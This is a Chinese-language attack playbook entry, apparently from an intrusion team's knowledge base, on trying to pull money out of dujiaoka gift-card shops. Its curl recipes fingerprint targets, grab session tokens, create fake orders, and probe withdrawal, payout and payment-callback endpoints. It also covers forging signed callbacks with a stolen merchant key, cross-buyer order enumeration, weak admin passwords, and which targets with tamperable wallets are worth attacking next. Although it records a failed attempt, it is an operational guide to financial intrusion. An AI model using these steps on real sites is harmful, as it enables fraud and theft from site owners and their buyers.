# 独角数卡(dujiaoka)礼品卡站 —— 资金下发链路验证（结论：未成功，结构性无下发面）

> 结论先行：**这类站是「买家付钱给站主」的进货型发卡网。收单侧（订单数据面）能打通，但没有代付/提现/结算/下发出口，资金方向不可逆 → 「实际下发到账」不可达。** 本条目是把「未成功」写清卡点的取证清单，判据与 KB#587 一致，实例为礼品卡商城站（在售真实美区 Apple Gift Card）。

## 0. 前置
- 目标形态：Laravel + 独角数卡路由（`/order-search`、`/buy/{gid}`、`/create-order`、`/bill/{sn}`、`/detail-order-sn/{sn}`），Dcat Admin 后台 `/admin`。
- 无需登录、无需账号；全程只读、零付款。
- 本机直连 `curl -ks --noproxy '*'`（有代理池时加 `-x`），必须带真实浏览器 UA。

## 1. 链路还原（照着做）
```bash
H=https://TARGET; UA="Mozilla/5.0 ... Chrome/124.0"
# 1.1 指纹 + 匿名 token（务必同源 cookie jar，否则 POST 419）
curl -ks -A "$UA" -c jar "$H/order-search" -o os.html
T=$(grep -o 'name="_token" value="[^"]*"' os.html | head -1 | sed 's/.*value="//;s/"$//')
# 1.2 商品页：看 payway 有几种，价格/库存
curl -ks -A "$UA" "$H/buy/<gid>" | grep -o 'data-type="[^"]*" data-id="[^"]*" data-name="[^"]*"'
# 1.3 自造一笔待支付单（只为拿收银页与 SN；零付款，不提交真实支付）
curl -ks -A "$UA" -b jar -c jar -X POST "$H/create-order" \
  -d "_token=$T&gid=<gid>&email=probe@example.invalid&by_amount=1&payway=<id>" -D -
#    → 302 Location: /bill/<SN>
# 1.4 收银页：确认资金去向
curl -ks -A "$UA" "$H/bill/<SN>" | grep -o 'pay-gateway/[^"]*'
#    典型：/pay-gateway/%252Fpay%252Fyipay%252Falipay%252F<SN>（双层编码 → /pay/yipay/alipay/<SN>）
```

实测通道表（本实例）：

| gid | 商品 | 售价 | 收款方式 |
|---|---|---|---|
| 18 / 25 / 29 | 美区 Apple Gift Card $3 / $30 / $200 | ¥35.90 / ¥239.90 / ¥1459.90 | **仅支付宝** `data-type="alipay" data-id="14"`，落地 yipay（易支付）→ 支付宝 |

要点：`/buy/{gid}` 表单含 `img_verify_code`（图形验证码）前置；`/bill/{sn}` 只有「立即支付」一个出口。
**资金方向 = 买家 → 站主**，没有「站主 → 第三方」的任何通道。

## 2. 下发面逐项证否（决定能不能写「到账」）
```bash
for p in /user/recharge/index /user/personal/purchaseRecord /user/personal/withdraw \
         /user/withdraw /withdraw /payout /user/payout /api/v1/withdraw /user/personal; do
  printf '%-34s' "$p"; curl -ks -o /dev/null -w '%{http_code}\n' -A "$UA" "$H$p"; done
```
期望全 `404` ⇒ 买家侧无充值/提现/代付/下发入口，出款面不存在。

## 3. 回调面证否
```bash
for p in /pay/epusdt/notify_url /pay/yipay/notify_url /pay/wxmonitor/notify \
         /pay/alipay/notify_url /pay/alipay/return_url /pay/return; do
  printf '%-30s' "$p"; curl -ks -o /dev/null -w '%{http_code}\n' -A "$UA" "$H$p"; done
```
实测：`405 / 500 / 404 / 405 / 404 / 404` → 无可用可解析回调。
唯一在用的是 **yipay 收单回调**，且为强验签 `sign = md5(concat + pay_gateway.merchant_pem)`，KEY 仅后台可见（源码解析见 KB#620）。**即使拿到 KEY 伪造成功置单，结果只是「订单状态→已完成并发货」，仍不产生对外资金流出。**

## 4. 判定「无下发面」的条件（任一成立 + 后台无提现/代付模块即可止损）
- 商品页只有 1 种收款方式且为第三方收单（支付宝/易支付/微信个人码），无余额、无钱包；
- 买家侧 `/withdraw` `/payout` `/api/v1/withdraw` 等全 404；
- 所有 `/pay/*/notify_url` 为 404/405/500，或存在但强验签且 KEY 不可得；
- 后台 `/admin/pay` 只有「收单通道」，无代付/提现/转账下发配置。
→ 全部命中：**资金面 100% 靠站主从第三方收单方提现，技术上无法从买家侧制造出款，如实记「未成功」**。

## 5. 凭据缺口速查（拿不到就不必耗）
| 项 | 本实例状态 | 获取路径 |
|---|---|---|
| yipay 商户 pid / KEY | ✗ 仅后台 /admin/pay | 需先攻破后台或读到 DB `pay_gateway` |
| 后台账号 | ✗ 弱凭据全灭 | 弱口令/备份/.env |
| 有效会话 | 仅匿名 `_token`+`_session`/`<REDACTED>`，够查单 | — |
| 代付/提现凭证 | 不存在 | — |

## 6. 订单面（与资金无关，勿混写）
省略 `search_pwd` 的 `POST /search-order-by-email` 可跨买家枚举订单（IDOR 成立，详见 KB#680）。但发卡站的已完成订单交付区若是「联系客服 QQ/vx」占位、或为人工发货账号类，则**没有自动卡码、没有资金等价物流出**，不能据此写资金结论。

## 7. 汇报口径（必须）
- 订单面：按实际访问控制缺陷单独记（severity 视凭证面）。
- 资金面：写「**未成功**：链路还原到收单侧（唯一通道 yipay/支付宝），卡在 ① 无代付/提现/结算/下发端点（全 404）② 回调强验签且 merchant_pem 不可得 ③ 命中的订单为占位凭证无资金流出」。禁止把「接口 200 / 拿到订单 / 成功下单」写成「资金到账」。

## 8. 失败/误判常见原因
1. 把「回调 200」当可伪造：强验签时正文恒为 `fail`，没有参数 oracle，继续调参是空转。
2. 把「订单状态变已完成 / 拿到兑换凭证」当资金到账：那是资金等价物或发货动作，不是对外出款。
3. 在 `/withdraw` 全 404 的站上继续找绕过：这是结构性缺失，不是权限问题。
4. 忘记带 cookie jar 导致 POST 419，误判接口不可用。

## 9. 值得继续的形态（换方向）
只有当目标含：真钱包 RPC（可篡改 balance/负扣款）、带签名校验薄弱的第三方代付/转账 API、或已接管的后台含「代付/提现审批」时，才继续打资金面。纯发卡站到此为止。